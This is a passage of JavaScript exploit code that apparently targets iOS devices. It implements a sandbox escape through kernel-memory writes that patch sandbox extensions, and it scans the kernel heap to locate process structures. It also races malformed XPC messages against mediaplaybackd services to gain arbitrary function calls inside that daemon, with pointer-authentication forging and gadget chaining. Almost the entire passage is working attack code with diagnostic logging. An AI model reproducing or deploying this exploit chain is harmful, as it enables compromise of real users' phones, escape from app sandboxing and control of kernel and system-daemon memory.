    if (is_kernel_addr(da) && dl > 0n) {
      let buf = calloc(1n, 0x20n);
      uwrite8(buf, 0x2fn); // '/'
      kwrite(da, buf, 0x20n);
    }
    let chunk = calloc(1n, 0x20n);
    kread(ext + 0x40n, chunk, 0x20n);
    uwrite64(chunk + 0x08n, 1n);
    uwrite64(chunk + 0x10n, 0xFFFFFFFFFFFFFFFFn);
    kwrite(ext + 0x40n, chunk, 0x20n);
  }
  function sbx_patchchain(hdr) {
    let n = 0;
    for (let i = 0; i < 64 && is_kernel_addr(hdr); i++) {
      let ext = xpac(uread64(hdr + 0x8n));
      if (is_kernel_addr(ext)) { sbx_patchext(ext); n++; }
      let next = uread64(hdr);
      if (!next || !is_kernel_addr(next)) break;
      hdr = xpac(next);
    }
    return n;
  }
  function sbx_setrwclass(hdr) {
    let ext = xpac(uread64(hdr + 0x8n));
    if (!is_kernel_addr(ext)) return;
    let da = uread64(ext + 0x40n);
    if (!is_kernel_addr(da)) return;
    // Write "com.apple.app-sandbox.read-write" to da+32
    let rw_cstr = get_cstring("com.apple.app-sandbox.read-write");
    let rw_buf = gpu_fcall(GPU_CALLOC, 1n, 0x20n);
    for (let i = 0n; i < 0x20n; i++) {
      let b = uread8(rw_cstr + i);
      if (b == 0n) break;
      uwrite8(rw_buf + i, b);
    }
    kwrite(da + 32n, rw_buf, 0x20n);
    // Clear da+64
    let zeros = calloc(1n, 0x20n);
    kwrite(da + 64n, zeros, 0x20n);
    // Update hdr+0x10 to point to da+32
    let hb = calloc(1n, 0x20n);
    kread(hdr, hb, 0x20n);
    uwrite64(hb + 0x10n, da + 32n);
    kwrite(hdr, hb, 0x20n);
  }
  function sbx_escape(self_proc) {
    if (!self_proc) {
      LOG("[SBX] self_proc is NULL, cannot escape");
      return false;
    }
    let ucred = sbx_ucredbyproc(self_proc);
    if (!ucred) { LOG("[SBX] ucred not found"); return false; }
    let label = xpac(uread64(ucred + 0x78n));
    if (!is_kernel_addr(label)) { LOG("[SBX] label invalid: " + label.hex()); return false; }
    let sandbox = xpac(uread64(label + 0x10n));
    if (!is_kernel_addr(sandbox)) { LOG("[SBX] sandbox invalid: " + sandbox.hex()); return false; }
    let ext_set = xpac(uread64(sandbox + 0x10n));
    if (!is_kernel_addr(ext_set)) { LOG("[SBX] ext_set invalid: " + ext_set.hex()); return false; }
    LOG(`[SBX] ucred=${ucred.hex()} label=${label.hex()} sandbox=${sandbox.hex()} ext_set=${ext_set.hex()}`);
    // Patch each extension chain
    let patched = 0;
    for (let s = 0n; s < 16n; s++) {
      let hdr = xpac(uread64(ext_set + s * 8n));
      if (is_kernel_addr(hdr)) patched += sbx_patchchain(hdr);
    }
    LOG(`[SBX] patched ${patched} extensions`);
    // Set rw class on each extension
    let classed = 0;
    for (let s = 0n; s < 16n; s++) {
      let hdr = xpac(uread64(ext_set + s * 8n));
      if (is_kernel_addr(hdr) && is_kernel_addr(uread64(hdr + 0x10n))) {
        sbx_setrwclass(hdr);
        classed++;
      }
    }
    LOG(`[SBX] changed ${classed} extension classes`);
    // Fill empty hash slots
    let src = 0n;
    for (let s = 0n; s < 16n && !src; s++) {
      let h = xpac(uread64(ext_set + s * 8n));
      if (is_kernel_addr(h)) src = h;
    }
    if (src) {
      let filled = 0;
      for (let s = 0n; s < 16n; s++) {
        let h = uread64(ext_set + s * 8n);
        if (!h || !is_kernel_addr(h)) { uwrite64(ext_set + s * 8n, src); filled++; }
      }
      LOG(`[SBX] filled ${filled} empty hash slots`);
    }
    // Verify: try writing a file to /var/mobile/
    let test_path = get_cstring("/var/mobile/.sbx_test");
    let test_fd = gpu_fcall(func_resolve("open"), test_path, 0x601n, 0x1a4n);
    if (test_fd >= 0) {
      gpu_fcall(func_resolve("close"), test_fd);
      gpu_fcall(func_resolve("unlink"), test_path);
      LOG("[SBX] ESCAPED!");
      return true;
    }
    LOG("[SBX] verification failed, fd=" + test_fd);
    return false;
  }
  // Find our proc by scanning kernel memory for kernproc → walk to our proc
  // v5: bulk page reads (1 GPU call per 4KB page instead of 17), GPU state recovery
  function find_our_proc() {
    let our_pid = gpu_fcall(func_resolve("getpid"));
    LOG(`[SBX] our pid = ${our_pid}`);

    let kernel_base = globalThis.kernel_base_global || 0n;
    if (kernel_base <= 0xFFFFFFF000000000n) {
      LOG(`[SBX] kernel_base not available (${kernel_base.hex()})`);
      return 0n;
    }

    LOG(`[SBX] === find_our_proc v5 (bulk page scan) ===`);
    LOG(`[SBX] kernel_base = ${kernel_base.hex()}`);

    // Bulk page read strategy: copy 4KB kernel page directly into fast_scratchpad
    // (GPU address mapped to our shared ArrayBuffer at scratchpad_off).
    // After gpu_fcall(memcpy), page data is readable via fast_scratchpad_u64/u8
    // with ZERO additional GPU calls. This reduces per-page cost from ~17 GPU calls to 1.
    let page_size = 0x1000n;

    // Scan kernel heap for kernproc
    // kernproc: PID=0 at offset 0x60, comm="kernel" at offset 0x268
    let heap_start = 0xFFFFFFF080000000n;
    let heap_end = kernel_base;
    let kernproc_addr = 0n;
    let pages_scanned = 0;
    let candidates = 0;
    let timeouts = 0;
    let scan_start = Date.now();

    // Enable GPU read timeout: 200ms per spin-wait
    // If GPU IOMMU can't access the page, GPU hangs. Timeout lets us skip it.
    gpu_read_timeout_ms = 200;
    gpu_read_timed_out = false;

    LOG(`[SBX] Scanning kernel heap ${heap_start.hex()}..${heap_end.hex()} (${((heap_end - heap_start) >> 20n)}MB), timeout=200ms/page...`);
    for (let page = heap_start; page < heap_end; page += 0x1000n) {
      pages_scanned++;

      // Diagnostic: per-page log for first 8 pages
      if (pages_scanned <= 8) {
        LOG(`[SBX]   [page ${pages_scanned}] reading ${page.hex()}...`);
      }

      // Bulk read: single GPU memcpy of 4KB into fast_scratchpad
      // fast_scratchpad is mapped to our ArrayBuffer at scratchpad_off —
      // after this call, page data is directly readable via fast_scratchpad_u64/u8
      gpu_read_timed_out = false;
      gpu_fcall(func_resolve("memcpy"), fast_scratchpad, page, page_size);
      if (gpu_read_timed_out) {
        timeouts++;
        // GPU state recovery: skip next GPU call to let GPU finish old command
        // The timed-out memcpy may still be in GPU pipeline
        gpu_read_timed_out = false;
        if (pages_scanned <= 8) {
          LOG(`[SBX]   [page ${pages_scanned}] TIMEOUT (unmapped), skipping`);
        }
        continue;
      }

      // Quick zero-page check: read directly from ArrayBuffer (no GPU call!)
      // After gpu_fcall(memcpy) wrote page data to fast_scratchpad, it's in our
      // shared ArrayBuffer at the scratchpad offset — accessible via fast_scratchpad_u8/u64
      let first_nonzero = false;
      for (let wi = 0; wi < 512; wi++) {
        if (fast_scratchpad_u64[wi] !== 0n) { first_nonzero = true; break; }
      }
      if (!first_nonzero) {
        if (pages_scanned <= 8) LOG(`[SBX]   [page ${pages_scanned}] all-zero, skip`);
        continue;
      }

      // Scan page for PID=0 candidates at 0x100-byte intervals
      // All reads from local ArrayBuffer — zero GPU calls per candidate!
      for (let off = 0x60n; off < 0x1000n; off += 0x100n) {
        // Read PID (u32 at struct+0x60) from local buffer
        let pid = Number(fast_scratchpad_u64[Number(off) >> 3] & 0xFFFFFFFFn);
        if (pid !== 0) continue;

        candidates++;
        let base = page + off - 0x60n;

        // Verify kernproc: check comm field at offset 0x268 = "kernel"
        // comm is at struct_base + 0x268. Since base = page + off - 0x60,
        // comm in buffer is at off + 0x208 (i.e. off - 0x60 + 0x268)
        let comm_buf_off = Number(off) + 0x208;
        if (comm_buf_off + 8 > 0x1000) continue; // comm crosses page boundary

        let comm_val = fast_scratchpad_u64[comm_buf_off >> 3];
        // "kernel\0\0" as little-endian u64 = 0x00006C656E72656B
        if (comm_val === 0x00006C656E72656Bn) {
          kernproc_addr = base;
          globalThis.kernproc_addr_global = kernproc_addr; // Save for pe_main
          LOG(`[SBX] >>> FOUND kernproc at ${base.hex()} (page ${pages_scanned}, candidate #${candidates})`);
          break;
        }
      }
      if (kernproc_addr !== 0n) break;

      // Progress: every 16384 pages (~64MB)
      if ((pages_scanned & 0x3FFF) === 0) {
        let mb = ((page - heap_start) >> 20n);
        let total_mb = ((heap_end - heap_start) >> 20n);
        let scan_ms = Date.now() - scan_start;
        LOG(`[SBX]   scan: ${mb}MB / ${total_mb}MB (${pages_scanned} pages), ${candidates} cands, ${timeouts} timeouts, ${scan_ms}ms`);
      }
    }

    // Disable timeout, restore normal GPU operation
    gpu_read_timeout_ms = 0;
    gpu_read_timed_out = false;
    let scan_ms = Date.now() - scan_start;
    LOG(`[SBX] Heap scan done: ${pages_scanned} pages, ${candidates} cands, ${timeouts} timeouts, kernproc=${kernproc_addr.hex()}, ${scan_ms}ms`);

    if (kernproc_addr === 0n) {
      LOG(`[SBX] kernproc not found in any scan, returning 0`);
      return 0n;
    }

    // Walk proc list from kernproc to find our proc
    LOG(`[SBX] Walking proc list from kernproc ${kernproc_addr.hex()}...`);
    let proc = kernproc_addr;
    for (let i = 0; i < 4096 && is_kernel_addr(proc); i++) {
      let pid;
      try { pid = uread32(proc + 0x60n); } catch(e) { break; }
      if (pid == our_pid) {
        LOG(`[SBX] found our proc at ${proc.hex()} (pid=${pid})`);
        return proc;
      }
      let next;
      try { next = xpac(uread64(proc)); } catch(e) { break; }
      if (!next || !is_kernel_addr(next)) break;
      proc = next;
    }

    LOG(`[SBX] our proc (pid=${our_pid}) not found in proc list`);
    return 0n;
  }

  function sbx1sbx1() {
    let kr = KERN_SUCCESS;
    LOG("Sbx1 starting...");
    // Log device info for version verification
    let _dev_str = "";
    for (let _di = 0n; _di < 32n; _di++) { let _dc = wc_uread64(device_machine + _di); if (_dc == 0n) break; _dev_str += String.fromCharCode(Number(_dc & 0xFFn)); }
    LOG("[DIAG] device: " + _dev_str + " iOS: " + (navigator.userAgent.match(/iPhone OS ([0-9_]+)/)?.[1] || "unknown"));
    if (wc_strstr(device_machine, wc_get_cstring("iPhone11,")) != 0n) {
      is_a12_devices = true;
      LOG("Running on A12 Devices");
    } else {
      is_a12_devices = false;
      LOG("Running on non-A12 Devices");
    }
    let surface = create_iosurface(surface_size);
    let spray_memory_object = setup_guess_address(surface);
    let sbx1sbx1_ctx = sbx1sbx1_exp(SBX1SBX1_EXP_SIZE);
    if (sbx1sbx1_ctx === undefined) {
      LOG("[!] sbx1sbx1_exp failed to create writable EXP memory, aborting sbx1sbx1()");
      return false;
    }
    LOG(`connection: ${sbx1sbx1_ctx.connection.hex()}`);
    LOG(`source_surface: ${sbx1sbx1_ctx.source_surface.hex()}`);
    LOG(`source_surface_address: ${sbx1sbx1_ctx.source_surface_address.hex()}`);
    LOG(`source_surface_size: ${sbx1sbx1_ctx.source_surface_size.hex()}`);
    LOG(`destination_surface: ${sbx1sbx1_ctx.destination_surface.hex()}`);
    LOG(`destination_surface_address: ${sbx1sbx1_ctx.destination_surface_address.hex()}`);
    LOG(`destination_surface_size: ${sbx1sbx1_ctx.destination_surface_size.hex()}`);
    let test = calloc(1n, 8n);
    uwrite64(test, 0xbabababababababan);
    sbx1sbx1_exp_write_prepare(sbx1sbx1_ctx, test, 8n);
    sbx1sbx1_exp_write_perform(sbx1sbx1_ctx);
    let key_hdr_sz = 0x28n;
    let big_key_size = PAGE_SIZE * 8n - key_hdr_sz;
    let small_key_size = PAGE_SIZE * 4n - key_hdr_sz;
    let random_key_size = PAGE_SIZE * 1n - key_hdr_sz;
    let big_key = calloc(1n, big_key_size);
    let small_key = calloc(1n, small_key_size);
    let random_key = calloc(1n, random_key_size);
    memset(big_key, 0x41n, big_key_size - 1n);
    memset(small_key, 0x42n, small_key_size - 1n);
    memset(random_key, 0x43n, random_key_size - 1n);
    let o = oxpc_dictionary_alloc();
    let null_o = oxpc_null_alloc();
    oxpc_dictionary_append(o, big_key, null_o);
    uwrite8(big_key, uread8(big_key) + 0x1);
    for (let i = 0n; i < 4n; i++) {
      oxpc_dictionary_append(o, small_key, null_o);
      uwrite8(small_key, uread8(small_key) + 0x1);
    }
    oxpc_dictionary_append(o, big_key, null_o);
    oxpc_dictionary_append(o, random_key, null_o);
    free(big_key);
    free(small_key);
    free(random_key);
    let port_ptr = new_uint64_t();
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, port_ptr);
    let port = uread32(port_ptr);
    mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    let payload = oxpc_object_serialize_with_header(o);
    let port_list = payload["ports"];
    let serialized_payload_size = payload["total_size"];
    let serialized_payload = payload["buffer"];
    oxpc_port_list_append(port_list, port);
    let magic_ptr = new_uint64_t(0x41414142n);
    let start_of_target_string = memmem(serialized_payload, serialized_payload_size, magic_ptr, 0x4n);
    assert(start_of_target_string != NULL, "Failed to find target string");
    uwrite8(start_of_target_string, 0x41);
    let end_of_target_string = start_of_target_string + big_key_size;
    let end_of_target_string_page = trunc_page(end_of_target_string);
    let ool_string_offset = start_of_target_string - serialized_payload;
    let target_offset = end_of_target_string - end_of_target_string_page - 1n;
    LOG("end_of_target_string_page: " + end_of_target_string_page.hex());
    LOG("target_offset: " + target_offset.hex());
    let original_ool_page = calloc(1n, PAGE_SIZE);
    memcpy(original_ool_page, end_of_target_string_page, PAGE_SIZE);
    let tmp_ptr = new_uint64_t(end_of_target_string_page);
    let cur_protection_ptr = new_uint64_t(VM_PROT_DEFAULT);
    let max_protection_ptr = new_uint64_t(VM_PROT_DEFAULT);
    kr = mach_vm_remap(mach_task_self(), tmp_ptr, PAGE_SIZE, 0n, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, mach_task_self(), sbx1sbx1_ctx.destination_surface_address + MAX_TRANSFER_BYTES, 1n, cur_protection_ptr, max_protection_ptr, VM_INHERIT_NONE);
    assert(kr == KERN_SUCCESS);
    sbx1sbx1_exp_write_prepare_and_perform(sbx1sbx1_ctx, original_ool_page, PAGE_SIZE);
    let buffer_size = 16n + 1n;
    let original_buffer = calloc(1n, buffer_size);
    memcpy(original_buffer, original_ool_page + target_offset, buffer_size);
    let modified_buffer = calloc(1n, buffer_size);
    uwrite8(modified_buffer, 0x41);
    uwrite64(modified_buffer + 1n, 0xbabababababababan);
    let n_of_exp_write_threads = 1n;
    let n_of_current_exp_write_threads = 1n;
    let exp_write_threads = [];
    LOG(`Using ${n_of_exp_write_threads} EXP target threads for this configuration.`);
    for (let i = 0n; i < n_of_exp_write_threads; i++) {
      exp_write_threads[i] = sbx1sbx1_exp_write_thread_setup(sbx1sbx1_ctx, buffer_size, original_buffer, modified_buffer, target_offset);
    }
    let success = false;
    let services = ["com.apple.coremedia.mediaplaybackd.asset.xpc", "com.apple.coremedia.mediaplaybackd.assetimagegenerator.xpc", "com.apple.coremedia.mediaplaybackd.cpe.xpc", "com.apple.coremedia.mediaplaybackd.cpeprotector.xpc", "com.apple.coremedia.mediaplaybackd.figcontentkeyboss.xpc", "com.apple.coremedia.mediaplaybackd.figcontentkeysession.xpc", "com.apple.coremedia.mediaplaybackd.figcpecryptor.xpc", "com.apple.coremedia.mediaplaybackd.figmetriceventtimeline.xpc", "com.apple.coremedia.mediaplaybackd.formatreader.xpc", "com.apple.coremedia.mediaplaybackd.visualcontext.xpc"];
    let services_idx = 0n;
    set_realtime_priority(gpu_fcall(PTHREAD_SELF), 0, 50, 50);
    pthread_yield_np(pthread_self());
    for (let attempt = 0n; attempt < 8n; attempt++) {
      if (services_idx >= services.length) {
        break;
      }
      let TARGET_XPC_SERVICE = services[services_idx];
      let connection = xpcjs_xpc_connect(TARGET_XPC_SERVICE);
      if (connection == null) {
        LOG(`connection failed, retrying again with a different endpoint...`);
        continue;
      }
      LOG(`connected to ${TARGET_XPC_SERVICE}`);
      LOG(`connection client_port: ${connection["client_port"].hex()}`);
      LOG(`connection reply_port: ${connection["reply_port"].hex()}`);
      let test_msg = test_msg_create(connection);
      let message = oxpc_build_mach_message(serialized_payload, serialized_payload_size, 1n, port_list, connection["client_port"], connection["reply_port"]);
      let xpc_msg_size = message["message_size"];
      let xpc_msg = message["message"];
      let mach_msg_option = MACH_SEND_MSG | MACH_SEND_TIMEOUT;
      let mach_msg_send_size = xpc_msg_size;
      let mach_msg_rcv_size = xpc_msg_size + PAGE_SIZE;
      let mach_msg_rcv_name = connection["reply_port"];
      spray_guess_address(spray_memory_object, surface);
      uwrite64(modified_buffer + 1n + 8n, guess_address + 0x110n);
      let attempts_per_addr = 32768n;
      let n_of_max_exp_attempts = BigInt(guess_address_candidates.length) * attempts_per_addr;
      let yield_threshold = 512n;
      let current_addr_idx = 0n;
      let diag_success = 0n, diag_timeout = 0n, diag_error = 0n;
      let diag_last = Date.now();
      for (let exp_attempt = 0n; exp_attempt < n_of_max_exp_attempts; exp_attempt++) {
        // Rotate guess_address every attempts_per_addr tries
        let new_addr_idx = exp_attempt / attempts_per_addr;
        if (new_addr_idx != current_addr_idx) {
          current_addr_idx = new_addr_idx;
          guess_address = guess_address_candidates[Number(current_addr_idx)];
          uwrite64(modified_buffer + 1n + 8n, guess_address + 0x110n);
          LOG(`[DIAG] Switching to guess_address candidate #${current_addr_idx}: 0x${guess_address.toString(16)}`);
        }
        thread_group_unlock(exp_write_threads, n_of_current_exp_write_threads);
        kr = mach_msg(xpc_msg, mach_msg_option, mach_msg_send_size, 0n, 0n, 15n, MACH_PORT_NULL);
        if (kr != MACH_SEND_TIMED_OUT) {
          if (kr != KERN_SUCCESS) {
            diag_error++;
            LOG(`[!] Unexpected return code from mach_msg: ${kr.hex()} for exp_attempt: ${exp_attempt}, retrying...`);
            services_idx++;
            thread_group_lock(exp_write_threads, n_of_current_exp_write_threads);
            break;
          }
          diag_success++;
          if (exp_attempt != 0n && exp_attempt % yield_threshold == 0n) {
            thread_group_lock(exp_write_threads, n_of_current_exp_write_threads);
            let now = Date.now();
            LOG(`[DIAG] race: att=${exp_attempt} ok=${diag_success} to=${diag_timeout} err=${diag_error} thr=${n_of_current_exp_write_threads}/${n_of_exp_write_threads} ${now-diag_last}ms`);
            diag_last = now;
            pthread_yield_np(pthread_self());
            // Unlock all write threads simultaneously to maximize race window
            for (let _ti = 1n; _ti <= n_of_exp_write_threads; _ti++) {
              thread_group_unlock(exp_write_threads, _ti);
            }
          }
          // DIAG: log every 1000th attempt to track progress
          if (exp_attempt != 0n && exp_attempt % 1000n == 0n) {
            LOG(`[DIAG] exp_attempt=${exp_attempt}, kr=0x${kr.toString(16)}, n_threads=${n_of_current_exp_write_threads}`);
          }
          if (exp_attempt > n_of_max_exp_attempts - 32n) {
            LOG(`too many attempts, exp_attempt: ${exp_attempt}...`);
            thread_group_lock(exp_write_threads, n_of_current_exp_write_threads);
            return false;
          }
          thread_group_lock(exp_write_threads, n_of_current_exp_write_threads);
          n_of_current_exp_write_threads = (n_of_current_exp_write_threads + 1n) % n_of_exp_write_threads;
          if (n_of_current_exp_write_threads == 0n) {
            n_of_current_exp_write_threads = 1n;
          }
          continue;
        }
        diag_timeout++;
        thread_group_lock(exp_write_threads, n_of_current_exp_write_threads);
        LOG(`[DIAG] race: TIMEOUT #${exp_attempt} (ok=${diag_success} to=${diag_timeout} err=${diag_error}) guess=0x${guess_address.toString(16)}`);
        LOG(`Likely successful EXP bypass attempt (#${exp_attempt}), checking...`);
        kr = mach_msg(test_msg.msg, MACH_SEND_MSG | MACH_SEND_TIMEOUT | MACH_RCV_MSG | MACH_RCV_TIMEOUT, test_msg.msg_size, test_msg.msg_size + PAGE_SIZE, connection["reply_port"], 15n, MACH_PORT_NULL);
        if (kr != MACH_SEND_TIMED_OUT) {
          LOG("[x] Error: Daemon likely crashed, retrying...");
          break;
        }
        success = true;
        break;
      }
      let alive = false;
      if (success) {
        let remote_wait_start = Date.now();
        while (true) {
          surface_address_remote = uread64(surface_address + 0x8n);
          if (surface_address_remote != 0n) {
            break;
          }
          if (Date.now() - remote_wait_start > 30000) {
            LOG("[!] TIMEOUT waiting for surface_address_remote after 30s");
            break;
          }
        }
        LOG(`surface_address_remote: ${surface_address_remote.hex()}`);
        LOG("[DIAG] sbx1sbx1: about to call setup_nativefcall_fcall");
        setup_nativefcall_fcall();
        {
          LOG("[i] nativefcall setup done...");
          LOG("[DIAG] sbx1sbx1: calling usleep(5000)");
          lazy_fcall("usleep", 5n * 1000n);
          LOG("[DIAG] sbx1sbx1: usleep returned, calling mpd_fcall_noreturn(CALLOC)");
          mpd_fcall_noreturn(CALLOC, 0x100n, 1n, 0n, 0n, 0n, 0n, 0n, 0n);
          LOG("[DIAG] sbx1sbx1: mpd_fcall_noreturn issued, entering alive check loop");
          let alive_check_start = Date.now();
          let alive_last_log = alive_check_start;
          while (true) {
            let interval = Date.now();
            let test_msg = test_msg_create(connection);
            kr = mach_msg(test_msg.msg, MACH_SEND_MSG | MACH_SEND_TIMEOUT | MACH_RCV_MSG | MACH_RCV_TIMEOUT, test_msg.msg_size, test_msg.msg_size + PAGE_SIZE, connection["reply_port"], 1n, MACH_PORT_NULL);
            interval = Date.now() - interval;
            let now = Date.now();
            if (now - alive_last_log > 5000) {
              LOG(`[DIAG] sbx1sbx1: alive check loop, kr=${kr.hex()} elapsed=${now - alive_check_start}ms`);
              alive_last_log = now;
            }
            if (now - alive_check_start > 60000) {
              LOG("[!] TIMEOUT in alive check loop after 60s, aborting");
              services_idx = 0n;
              alive = false;
              break;
            }
            LOG(`msg took: ${interval} ms`);
            if (kr == MACH_SEND_TIMED_OUT) {
              if (mpd_fcall_check_for_return() == false) {
                continue;
              }
              LOG(`[i] calloc() survived !!!`);
              alive = true;
              break;
            } else {
              LOG(`[!] calloc() crashed ${kr.hex()} !!! Probably wrong malloc_zones guess address !!!`);
              services_idx = 0n;
              alive = false;
              break;
            }
          }
        }

        //mach_port_deallocate(mach_task_self(), connection["reply_port"]);
        mach_port_deallocate(mach_task_self(), connection["client_port"]);

        if (alive) {
          break;
        }
      }
    }
    if (success == false) {
      LOG("[x] Error: Reached maximum number of attempts, aborting...");
      return false;
    }
    LOG("done");
    return true;
  }
  function mpd_fcall_check_for_return() {
    let final_fcall_buf_local = surface_address + 0x400n;
    let mpd_fcall_retval_ptr = final_fcall_buf_local + 0x28n;
    let r = uread64(mpd_fcall_retval_ptr);
    if (r != 0xcafedeadn) {
      return true;
    } else {
      return false;
    }
  }
  const MPD_FCALL_TIMED_OUT = 1n;
  const MPD_FCALL_DEFAULT_TIMEOUT = 500n;
  function mpd_fcall_internal(address, x0, x1, x2, x3, x4, x5, x6, x7, noreturn, do_exit = false, timeout = false, pollMarkers = null) {
    let nativefcall_buf_local = surface_address + 0x100n;
    let final_fcall_buf_local = surface_address + 0x400n;
    let final_fcall_args_local = surface_address + 0x500n;
    let final_fcall_buf_remote = surface_address_remote + 0x400n;
    let final_fcall_args_remote = surface_address_remote + 0x500n;
    uwrite64(final_fcall_args_local + 0n * 0x8n, x0);
    uwrite64(final_fcall_args_local + 1n * 0x8n, x1);
    uwrite64(final_fcall_args_local + 2n * 0x8n, x2);
    uwrite64(final_fcall_args_local + 3n * 0x8n, x3);
    uwrite64(final_fcall_args_local + 4n * 0x8n, x4);
    uwrite64(final_fcall_args_local + 5n * 0x8n, x5);
    uwrite64(final_fcall_args_local + 6n * 0x8n, x6);
    uwrite64(final_fcall_args_local + 7n * 0x8n, x7);
    let mpd_fcall_retval_ptr = final_fcall_buf_local + 0x28n;
    uwrite64(mpd_fcall_retval_ptr, 0xcafedeadn);
    nativefcall_insert_fcall(final_fcall_buf_local, final_fcall_buf_remote, address, final_fcall_args_remote, true);
    uwrite64(nativefcall_buf_local, pacia(_4_fcalls + 12n * 4n, 0n));
    if (noreturn) {
      return;
    }
    let start = Date.now();
    let last_log = start;
    while (uread64(mpd_fcall_retval_ptr) == 0xcafedeadn) {
      let now = Date.now();
      if (now - last_log > 5000) {
        LOG(`[DIAG] mpd_fcall waiting for return, addr=${address.hex()} x0=${x0.hex()} elapsed=${now - start}ms`);
        if (pollMarkers) {
          let pm0 = uread64(pollMarkers + 0x3F00n);
          let pm1 = uread64(pollMarkers + 0x3F08n);
          let pm1b = uread64(pollMarkers + 0x3F18n);
          let pm2 = uread64(pollMarkers + 0x3F20n);
          LOG(`[DIAG] mpd_fcall poll marker: [0x3F00]=${pm0.hex()} [0x3F08]=${pm1.hex()} [0x3F18]=${pm1b.hex()} [0x3F20]=${pm2.hex()}`);
        }
        last_log = now;
      }
      if (typeof timeout === 'bigint') {
        if (now - start > Number(timeout)) {
          LOG(`[DIAG] mpd_fcall TIMEOUT after ${now - start}ms, addr=${address.hex()} x0=${x0.hex()}`);
          return 0xDEADn;
        }
      } else if (timeout) {
        // old boolean/MPD_FCALL_DEFAULT_TIMEOUT path
        let interval = now - start;
        if (interval > MPD_FCALL_DEFAULT_TIMEOUT) {
          return MPD_FCALL_TIMED_OUT;
        }
      } else if (now - start > 15000) {
        LOG(`[DIAG] mpd_fcall TIMEOUT after 15s, addr=${address.hex()} x0=${x0.hex()}`);
        return 0xDEADn;
      }
    }
    let return_value = uread64(mpd_fcall_retval_ptr);
    return return_value;
  }
  function mpd_fcall(address, x0 = 0n, x1 = 0n, x2 = 0n, x3 = 0n, x4 = 0n, x5 = 0n, x6 = 0n, x7 = 0n) {
    return mpd_fcall_internal(address, x0, x1, x2, x3, x4, x5, x6, x7, false);
  }
  function mpd_fcall_noreturn(address, x0 = 0n, x1 = 0n, x2 = 0n, x3 = 0n, x4 = 0n, x5 = 0n, x6 = 0n, x7 = 0n) {
    return mpd_fcall_internal(address, x0, x1, x2, x3, x4, x5, x6, x7, true);
  }
  function mpd_fcall_noreturn_exit(address, x0 = 0n, x1 = 0n, x2 = 0n, x3 = 0n, x4 = 0n, x5 = 0n, x6 = 0n, x7 = 0n) {
    return mpd_fcall_internal(address, x0, x1, x2, x3, x4, x5, x6, x7, true, true);
  }
  function mpd_fcall_timeout(address, x0 = 0n, x1 = 0n, x2 = 0n, x3 = 0n, x4 = 0n, x5 = 0n, x6 = 0n, x7 = 0n) {
    return mpd_fcall_internal(address, x0, x1, x2, x3, x4, x5, x6, x7, false, false, true);
  }
  function mpd_read64(address) {
    uwrite64(surface_address + 0x2100n, 0n);
    mpd_fcall(MEMCPY, surface_address_remote + 0x2100n, address, 8n, 0n, 0n, 0n, 0n, 0n);
    return uread64(surface_address + 0x2100n);
  }
  function mpd_write64(address, value) {
    uwrite64(surface_address + 0x2100n, value);
    mpd_fcall(MEMCPY, address, surface_address_remote + 0x2100n, 8n, 0n, 0n, 0n, 0n, 0n);
  }
  function round_down_power_of_two(n) {
    if (n < 1n) {
      return 0n;
    }
    let power = 1n;
    while (power <= n) {
      power <<= 1n;
    }
    return power >> 1n;
  }
  function get_event_handler_block() {
    let event_handler_block = calloc(1n, 0x100n);
    uwrite64(event_handler_block + 8n * 1n, 0x50000000n);
    let event_handler_block_impl = xpac(func_resolve("getpid"));
    let event_handler_block_impl_addr = event_handler_block + 0x10n;
    let event_handler_block_impl_sign = pacia(event_handler_block_impl, event_handler_block_impl_addr);
    uwrite64(event_handler_block_impl_addr, event_handler_block_impl_sign);
    return event_handler_block;
  }
  function nativefcall_insert_fcall(x0_local, x0_remote, pc, args, get_return_value) {
    let target_pc = 0n;
    let load_x1x3x8_args_local = 0n;
    let load_x1x3x8_args_remote = 0n;
    if (get_return_value) {
      load_x1x3x8_args_local = x0_local + 0x40n;
      load_x1x3x8_args_remote = x0_remote + 0x40n;
      uwrite64(x0_local + 0x0n, load_x1x3x8_args_remote);
      uwrite64(x0_local + 0x8n, pacia(load_x1x3x8, 0n));
      target_pc = _CFObjectCopyProperty;
    } else {
      load_x1x3x8_args_local = x0_local;
      load_x1x3x8_args_remote = x0_remote;
      target_pc = load_x1x3x8;
    }
    uwrite64(load_x1x3x8_args_local + 0x20n, load_x1x3x8_args_remote + 0x40n);
    uwrite64(load_x1x3x8_args_local + 0x28n, args - 0x10n);
    uwrite64(load_x1x3x8_args_local + 0x30n, pacia(pc.noPAC(), 0xC2D0n));
    uwrite64(load_x1x3x8_args_local + 0x50n, pacia(fcall_14_args_write_x8, load_x1x3x8_args_remote + 0x50n));
    return target_pc;
  }
  function setup_nativefcall(surface, x0_local, x0_remote) {
    let surface_id = IOSurfaceGetID(surface);
    let surface_address = IOSurfaceGetBaseAddress(surface);
    LOG(`surface_address: ${surface_address.hex()}`);
    LOG(`surface_id: ${surface_id.hex()}`);
    let first_fcall_args_local = x0_local + 0x100n;
    let lookup_surface_buf_local = x0_local + 0x200n;
    let lookup_surface_args_local = x0_local + 0x300n;
    let first_fcall_args_remote = x0_remote + 0x100n;
    let lookup_surface_buf_remote = x0_remote + 0x200n;
    let lookup_surface_args_remote = x0_remote + 0x300n;
    uwrite64(lookup_surface_args_local, surface_id);
    let lookup_wrapper_pc = nativefcall_insert_fcall(lookup_surface_buf_local, lookup_surface_buf_remote, func_resolve("IOSurfaceLookup").noPAC(), lookup_surface_args_remote, false);
    uwrite64(first_fcall_args_local, lookup_surface_buf_remote);
    uwrite64(first_fcall_args_local + 0x18n, pacia(lookup_wrapper_pc, 0x4EB9n));
    uwrite64(first_fcall_args_local + 0x20n, pacia(func_resolve("IOSurfaceGetBaseAddress").noPAC(), 0x76DFn));
    uwrite64(first_fcall_args_local + 0x28n, pacia(store_x0_x0, 0x1558n));
    uwrite64(first_fcall_args_local + 0x30n, pacia(self_loop, 0x4F6Bn));
    uwrite64(surface_address, pacia(self_loop, 0n));
    let first_fcall_pc = nativefcall_insert_fcall(x0_local, x0_remote, _4_fcalls, first_fcall_args_remote, false);
    uwrite64(x0_local + 0x10n, pacia(first_fcall_pc, x0_remote + 0x10n));
  }
  function setup_nativefcall_fcall() {
    LOG("[DIAG] setup_nativefcall_fcall: start");
    let nativefcall_buf_local = surface_address + 0x100n;
    let nativefcall_args_local = surface_address + 0x200n;
    let nativefcall_fcall_buf_local = surface_address + 0x300n;
